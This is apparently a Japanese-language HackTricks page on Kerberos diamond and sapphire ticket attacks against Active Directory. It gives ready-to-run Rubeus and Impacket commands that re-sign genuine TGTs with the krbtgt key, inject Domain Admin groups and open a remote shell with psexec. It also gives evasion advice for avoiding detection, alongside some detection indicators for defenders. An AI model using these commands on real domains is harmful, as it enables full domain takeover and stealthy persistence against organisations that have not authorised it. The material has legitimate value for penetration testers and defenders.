# <span class="translation-source-anchor" id="diamond-ticket"></span>ダイヤモンドチケット

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="diamond-ticket-1"></span>ダイヤモンドチケット

**ゴールデンチケットと同様に**、ダイヤモンドチケットは、**任意のユーザーとして任意のサービスにアクセス**できるTGTです。ゴールデンチケットは完全にオフラインで偽造され、そのドメインのkrbtgtハッシュで暗号化された後、使用するためにログオンセッションに渡されます。ドメインコントローラーは、自身が正当に発行したTGTを追跡していないため、自身のkrbtgtハッシュで暗号化されたTGTを問題なく受け入れます。<sup>[[1]](#references)</sup>

ゴールデンチケットの使用を検出する一般的な手法は2つあります。

- 対応するAS-REQがないTGS-REQを探します。
- Mimikatzのデフォルト設定である有効期間10年など、不自然な値が設定されたTGTを探します。

**ダイヤモンドチケット**は、**ドメインコントローラーが発行した正規のTGTのフィールドを変更**して作成します。これは、**TGT**を**要求**し、ドメインのkrbtgtハッシュで**復号**し、チケットの必要なフィールドを**変更**した後、**再暗号化する**ことで実現します。これにより、ゴールデンチケットの**前述した2つの欠点を克服できます**。理由は次のとおりです。<sup>[[1]](#references)</sup>

- TGS-REQの前にAS-REQが発生します。
- TGTはドメインコントローラーによって発行されるため、ドメインのKerberosポリシーに沿った正しい詳細情報がすべて含まれています。これらをゴールデンチケットに正確に偽装することもできますが、より複雑で、ミスが起きやすくなります。

### <span class="translation-source-anchor" id="requirements--workflow"></span>必要条件とワークフロー

- **暗号素材**：TGTの復号と再署名に必要なkrbtgt AES256キー（推奨）またはNTLMハッシュ。
- **正規のTGT BLOB**：`/tgtdeleg`、`asktgt`、`s4u`を使って取得するか、メモリからチケットをエクスポートして取得します。
- **コンテキストデータ**：対象ユーザーのRID、グループのRID/SID、および（任意で）LDAPから取得したPAC属性。
- **サービスキー**（サービスチケットを再生成する場合のみ）：偽装するサービスSPNのAESキー。

1. AS-REQを使って、制御下にある任意のユーザーのTGTを取得します（Rubeusの`/tgtdeleg`は、資格情報なしでクライアントにKerberos GSS-APIのやり取りを実行させるため便利です）。
2. 返されたTGTをkrbtgtキーで復号し、PAC属性（ユーザー、グループ、ログオン情報、SID、デバイスクレームなど）を修正します。
3. 同じkrbtgtキーでチケットを再暗号化・再署名し、現在のログオンセッションに注入します（`kerberos::ptt`、`Rubeus.exe ptt`など）。
4. 必要に応じて、有効なTGT BLOBと対象サービスのキーを指定してサービスチケットに対してもこの処理を繰り返し、通信上での検知を回避します。

### <span class="translation-source-anchor" id="updated-rubeus-tradecraft-2024"></span>Rubeusの最新トレードクラフト（2024年以降）

Huntressによる最近の取り組みでは、以前はゴールデン／シルバーチケットにしか存在しなかった`diamond`アクションを、`/ldap`と`/opsec`の機能改善を移植して最新化しました。`/ldap`はLDAPへのクエリ**と** SYSVOLのマウントを通じて実際のPACコンテキストを取得し、アカウント／グループ属性に加えてKerberos／パスワードポリシー（例：`GptTmpl.inf`）を抽出します。一方、`/opsec`は、2段階の事前認証交換を行い、AESのみを使用して現実的なKDCOptionsを適用することで、AS-REQ/AS-REPのフローをWindowsと一致させます。これにより、PACフィールドの欠落やポリシーに合わない有効期間といった明白な兆候を大幅に減らせます。<sup>[[3]](#references)</sup>

```powershell
# Query RID/context data (PowerView/SharpView/AD modules all work)
Get-DomainUser -Identity <username> -Properties objectsid | Select-Object samaccountname,objectsid

# Craft a high-fidelity diamond TGT and inject it
./Rubeus.exe diamond /tgtdeleg \
  /ticketuser:svc_sql /ticketuserid:1109 \
  /groups:512,519 \
  /krbkey:<KRBTGT_AES256_KEY> \
  /ldap /ldapuser:MARVEL\loki /ldappassword:Mischief$ \
  /opsec /nowrap
```

- `/ldap`（省略可能な`/ldapuser`と`/ldappassword`を併用）は、ADとSYSVOLを照会して、対象ユーザーのPACポリシーデータを再現します。
- `/opsec`はWindows風のAS-REQ再試行を強制し、目立つフラグをゼロにしてAES256のみを使用します。
- `/tgtdeleg`を使うと、被害者の平文パスワードやNTLM/AESキーに触れることなく、復号可能なTGTを取得できます。

### <span class="translation-source-anchor" id="service-ticket-recutting"></span>サービスチケットの再生成

同じRubeusの更新で、TGSブロブにダイヤモンド手法を適用する機能も追加されました。`diamond`に**Base64エンコードされたTGT**（`asktgt`、`/tgtdeleg`、または以前に偽造したTGTから取得）、**サービスSPN**、および**サービスAESキー**を渡すと、KDCに接触することなく、現実的なサービスチケットを生成できます。つまり、より隠密性の高いシルバーチケットを作成できます。<sup>[[3]](#references)</sup>

```powershell
./Rubeus.exe diamond \
  /ticket:<BASE64_TGT_OR_KRB-CRED> \
  /service:cifs/dc01.lab.local \
  /servicekey:<AES256_SERVICE_KEY> \
  /ticketuser:svc_sql /ticketuserid:1109 \
  /ldap /opsec /nowrap
```

この手順は、サービスアカウントのキーをすでに掌握しており（例：`lsadump::lsa /inject`または`secretsdump.py`でダンプ済み）、新たなAS/TGS通信を発生させずに、ADポリシー、タイムライン、PACデータに完全に合致する単発のTGSを作成したい場合に最適です。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="sapphire-style-pac-swaps-2025"></span>サファイア型PACの差し替え（2025年）

「**サファイアチケット**」と呼ばれることもある新しい手法では、ダイヤモンドの「実際のTGT」を基盤に**S4U2self+U2U**を組み合わせ、特権PACを盗んで自分のTGTに挿入します。追加のSIDをでっち上げる代わりに、特権の高いユーザーを対象とするU2U S4U2selfチケットを要求し、その`sname`が権限の低い要求元を指すようにします。KRB_TGS_REQには、要求元のTGTを`additional-tickets`に含め、`ENC-TKT-IN-SKEY`を設定して、そのユーザーのキーでサービスチケットを復号できるようにします。次に、特権PACを抽出して正規のTGTに挿入し、krbtgtキーで再署名します。<sup>[[2]](#references)[[5]](#references)</sup>

Impacketの`ticketer.py`には、`-impersonate`と`-request`によるサファイア対応（KDCとのライブ通信）が追加されています。<sup>[[2]](#references)[[5]](#references)</sup>

```bash
python3 ticketer.py -request -impersonate 'DAuser' \
  -domain 'lab.local' -user 'lowpriv' -password 'Passw0rd!' \
  -aesKey '<krbtgt_aes256>' -domain-sid 'S-1-5-21-111-222-333'
# inject resulting .ccache
export KRB5CCNAME=lowpriv.ccache
python3 psexec.py lab.local/DAuser@dc.lab.local -k -no-pass
```

- `-impersonate`にはユーザー名またはSIDを指定できます。`-request`を使うには、チケットを復号・修正するために、ユーザーの有効な認証情報とkrbtgtキー素材（AES/NTLM）が必要です。

この手法を使う際の主なOPSEC上の手がかり：<sup>[[5]](#references)</sup>

- TGS-REQには`ENC-TKT-IN-SKEY`と`additional-tickets`（被害者のTGT）が含まれます。通常のトラフィックではまれです。
- `sname`は要求元ユーザーと同じであることが多く（セルフサービスアクセス）、イベントID 4769では呼び出し元と対象が同じSPN/ユーザーとして表示されます。
- 同じクライアントコンピューターからの4768/4769の組み合わせが記録されますが、CNAMEは異なります（権限の低い要求元と、特権PACの所有者）。

### <span class="translation-source-anchor" id="opsec--detection-notes"></span>OPSECと検知に関する注意点

- 従来のハンター向けヒューリスティック（ASを伴わないTGSや、10年単位の有効期間）はゴールデンチケットにも依然として当てはまりますが、ダイヤモンドチケットで主に表面化するのは、**PACの内容やグループの割り当てが不自然な場合**です。すべてのPACフィールド（ログオン時間、ユーザープロファイルパス、デバイスIDなど）を設定し、自動比較ですぐに偽造が見破られないようにします。<sup>[[3]](#references)</sup>
- **グループやRIDを必要以上に追加しないでください**。必要なのが`512`（Domain Admins）と`519`（Enterprise Admins）だけなら、それ以上は追加せず、対象アカウントがAD内の他の場所でもそれらのグループに属していると自然に見えることを確認してください。`ExtraSids`が多すぎると、偽造の手がかりになります。
- サファイア型のチケット差し替えは、U2Uの痕跡を残します。4769における`ENC-TKT-IN-SKEY` + `additional-tickets`、およびユーザー（多くの場合、リクエスト元）を指す`sname`と、偽造チケットを送信元とする後続の4624ログオンです。no-AS-REQの空白だけを探すのではなく、これらのフィールドを相関させてください。<sup>[[5]](#references)</sup>
- MicrosoftはCVE-2026-20833への対応として、**RC4サービスチケットの発行**を段階的に廃止し始めました。KDCでAESのみのetypeを強制すると、ドメインのセキュリティが強化されるとともに、diamond/sapphireのツールにも適合します（/opsecではすでにAESが強制されています）。偽造PACにRC4を混在させると、今後ますます目立つようになります。<sup>[[6]](#references)</sup>
- SplunkのSecurity Contentプロジェクトでは、diamondチケットの攻撃範囲テレメトリに加え、*Windows Domain Admin Impersonation Indicator*など、異常なイベントID 4768/4769/4624のシーケンスとPACグループの変更を相関させる検出機能を提供しています。このデータセットを再生する（または上記のコマンドで独自に生成する）と、T1558.001に対するSOCのカバレッジを検証できる一方、回避すべき具体的なアラートロジックも把握できます。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Palo Alto Unit 42 – 貴重な宝石：Kerberos攻撃の新世代（2022）](https://unit42.paloaltonetworks.com/next-gen-kerberos-attacks/)
- [2] [Core Security – Impacket：チケットを使った攻撃を楽しむ（2023）](https://www.coresecurity.com/core-labs/articles/impacket-we-love-playing-tickets)
- [3] [Huntress – Kerberos Diamond Ticketの再構築（2025）](https://www.huntress.com/blog/recutting-the-kerberos-diamond-ticket)
- [4] [Splunk Security Content – Diamond Ticketの攻撃データと検出機能（2023）](https://research.splunk.com/attack_data/be469518-9d2d-4ebb-b839-12683cd18a7c/)
- [5] [Хабр – 宝石の影の側面：Diamond & Sapphire Ticket（2025）](https://habr.com/ru/articles/891620/)
- [6] [Microsoft – CVE-2026-20833に対するRC4サービスチケットの強制](https://support.microsoft.com/en-us/topic/how-to-manage-kerberos-kdc-usage-of-rc4-for-service-account-ticket-issuance-changes-related-to-cve-2026-20833-1ebcda33-720a-4da8-93c1-b0496e1910dc)

{{#include ../../banners/hacktricks-training.md}}
